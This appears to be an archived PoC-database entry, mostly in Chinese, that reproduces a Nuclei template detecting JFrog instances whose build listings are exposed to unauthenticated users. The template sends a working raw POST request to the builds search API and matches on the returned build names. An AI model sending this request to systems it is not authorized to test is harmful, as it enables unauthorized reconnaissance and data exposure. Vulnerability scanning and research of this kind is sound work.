---
title: 'jfrog-unauth-build-exposed: JFrog Unauthentication Builds'
cve: ''
severity: 中危
type: ''
vendor: ''
product: JFrog
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jfrog-unauth-build-exposed.yaml
biupoc_url: https://poc.biu.life/ti/H54PsVnKnVx5KrIa9sn25dEwfM8mr93GEvHksAEFu8s8-QiX5xkQkXQWf9EYyE6VA1nSqVkTWun9lkmr344GWjNRW72TPJ8k2jM
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/jfrog-artifactory-build-exposure.yaml
- https://s4e.io/tools/jfrog-information-disclosure
- https://pentest-tools.com/vulnerabilities-exploits/jfrog-artifactory-build-exposure_28458
- https://orionx.foregenix.com/blog/jfrog-artifactory
- https://github.com/projectdiscovery/nuclei-templates
---

# jfrog-unauth-build-exposed: JFrog Unauthentication Builds

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H54PsVnKnVx5KrIa9sn25dEwfM8mr93GEvHksAEFu8s8-QiX5xkQkXQWf9EYyE6VA1nSqVkTWun9lkmr344GWjNRW72TPJ8k2jM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：JFrog
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JFrog Builds are exposed to Unauthenticated users.

## PoC

```yaml
id: jfrog-unauth-build-exposed

info:
  name: JFrog Unauthentication Builds
  author: dhiyaneshDK
  severity: medium
  description: JFrog Builds are exposed to Unauthenticated users.
  reference:
    - https://github.com/jaeles-project/jaeles-signatures/blob/master/common/jfrog-unauth-build-exposed.yaml
  metadata:
    max-request: 1
  tags: jfrog,vuln

http:
  - raw:
      - |
        POST /ui/api/v1/global-search/builds?jfLoader=true HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"name":"","before":"","after":"","direction":"desc","order_by":"date","num_of_rows":100}

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "last_build_number"
          - "build_name"
        condition: and
        part: body

      - type: word
        words:
          - application/json
        part: header

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203cf7ecbe95acad9e74cc4d7919530881e65c49f990a98ec6cc8621104fb0a7ae022100fcf97f9e49cc7ecbd2de295b3112f332c7fe55f16f632b42fac6905a73abd241:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jfrog-unauth-build-exposed-jfrog-unauthentication-builds.yaml`](../../pocs/2025/2025_jfrog-unauth-build-exposed-jfrog-unauthentication-builds.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jfrog-unauth-build-exposed.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/jfrog-artifactory-build-exposure.yaml
- https://s4e.io/tools/jfrog-information-disclosure
- https://pentest-tools.com/vulnerabilities-exploits/jfrog-artifactory-build-exposure_28458
- https://orionx.foregenix.com/blog/jfrog-artifactory
- https://github.com/projectdiscovery/nuclei-templates
